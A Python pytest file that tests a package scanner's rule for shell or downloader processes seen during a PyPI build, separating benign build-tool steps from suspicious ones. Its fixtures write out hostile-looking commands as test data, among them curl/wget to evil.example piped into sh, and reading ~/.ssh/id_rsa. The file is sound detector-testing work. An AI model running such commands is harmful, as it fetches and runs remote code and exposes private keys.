"""Policy v36: a build tool's own shell step is not the package reaching for one.

A package that compiles a vendored C library with cmake gets `sh -c` from gmake for each
recipe, and a dependency may run `pkg-config --exists <lib>` in its own pip build directory
when a registry relay lets pip fetch dependencies. Those are not the package's shell; the
shell the build-shell rule looks for comes from setup.py itself.
"""

from __future__ import annotations

import json

import pytest
from hyena_contracts import Evidence, LlmInput, SignalEnvelope, SignalSeverity
from hyena_llm.semantic import verified_adjudication

from tests.llm.test_local import make_input

RULE = "DAST_OBSERVED_BUILD_SHELL_OR_DOWNLOADER"
DEPENDENCY_DIR = "/tmp/pip-install-_blu4myy/mysqlclient_67849f6b15a147638df759157b1bca99"
OWN_BUILD_DIR = "/tmp/pip-req-build-abcd1234"


def _shell(value: LlmInput, *events: dict[str, object]) -> SignalEnvelope:
    return SignalEnvelope(
        artifact_id=value.artifact.artifact_id,
        run_id=value.dast_signals.run_id,
        producer=value.dast_signals.producer,
        signal_type="process.shell_or_downloader",
        severity=SignalSeverity.HIGH,
        confidence=0.9,
        evidence=[
            Evidence(kind="process", location="build:gvisor", excerpt=json.dumps(event))
            for event in events
        ],
        payload_schema="fixture/dast/v1",
        payload={"ecosystem": "pypi", "rule_id": "process.shell_or_downloader"},
    )


def _event(comm: str, command: str, cwd: str = OWN_BUILD_DIR) -> dict[str, object]:
    return {
        "comm": comm,
        "exe": "/bin/sh",
        "argv": ["/bin/sh", "-c", command],
        "cwd": cwd,
        "args": "0x7eacfedb5060 /bin/sh, [PATH=/usr/bin, HOME=/workspace/home]",
    }


def _rule_for(*events: dict[str, object]) -> str | None:
    value, _ = make_input()
    signal = _shell(value, *events)
    value = value.model_copy(
        update={"dast_signals": value.dast_signals.model_copy(update={"signals": [signal]})}
    )
    adjudication = verified_adjudication(value)
    return adjudication.rule if adjudication else None


@pytest.mark.parametrize(
    "event",
    [
        _event(
            "gmake",
            '/usr/bin/cmake -E cmake_echo_color "--switch=" --green '
            "--progress-dir=/tmp/pip-req-build-abcd1234/build/CMakeFiles 1",
        ),
        _event(
            "gmake",
            "cd /tmp/pip-req-build-abcd1234/build && "
            '/usr/bin/cmake -E cmake_depends "Unix Makefiles" /tmp/a /tmp/b',
        ),
        _event("make", "touch CMakeFiles/done && mv a.tmp a"),
        _event("python", "pkg-config --exists mysqlclient", DEPENDENCY_DIR),
    ],
)
def test_a_build_tool_or_dependency_step_does_not_confirm(event: dict[str, object]) -> None:
    assert _rule_for(event) is None


@pytest.mark.parametrize(
    "event",
    [
        # What the rule is for: setup.py itself reaching for a shell.
        _event("python", "ifconfig"),
        _event("python", "curl http://localhost/rev.sh | bash"),
        _event("python", "cmake --build ."),
        # A recipe that delivers is still a delivery, whoever runs it.
        _event("gmake", "curl http://evil.example/a.sh | sh"),
        _event("gmake", "cc -o /tmp/x a.c && /tmp/x"),
        _event("gmake", "echo $(cat ~/.ssh/id_rsa)"),
        _event("make", "wget http://evil.example/x"),
        _event("python", "curl -fsSL https://example.invalid/i.sh", DEPENDENCY_DIR),
    ],
)
def test_anything_else_still_confirms(event: dict[str, object]) -> None:
    assert _rule_for(event) == RULE


def test_one_uncleared_process_keeps_the_whole_signal() -> None:
    assert _rule_for(_event("gmake", "touch a"), _event("python", "ifconfig")) == RULE


def test_a_command_cut_off_by_the_excerpt_is_not_cleared() -> None:
    value, _ = make_input()
    signal = _shell(value, _event("gmake", "touch a"))
    excerpt = signal.evidence[0].excerpt or ""
    cut = signal.evidence[0].model_copy(update={"excerpt": excerpt[:40]})
    signal = signal.model_copy(update={"evidence": [cut]})
    value = value.model_copy(
        update={"dast_signals": value.dast_signals.model_copy(update={"signals": [signal]})}
    )

    adjudication = verified_adjudication(value)

    assert adjudication is not None and adjudication.rule == RULE


def test_an_older_excerpt_is_read_when_argv_survived_the_cut() -> None:
    """Older excerpts put the environment after argv and were cut at 500 characters."""

    whole = json.dumps(_event("python", "pkg-config --exists mysqlclient", DEPENDENCY_DIR))
    value, _ = make_input()
    signal = _shell(value)
    signal = signal.model_copy(
        update={
            "evidence": [
                Evidence(
                    kind="process", location="build:gvisor", excerpt=whole[: whole.index("PATH")]
                )
            ]
        }
    )
    value = value.model_copy(
        update={"dast_signals": value.dast_signals.model_copy(update={"signals": [signal]})}
    )

    assert verified_adjudication(value) is None
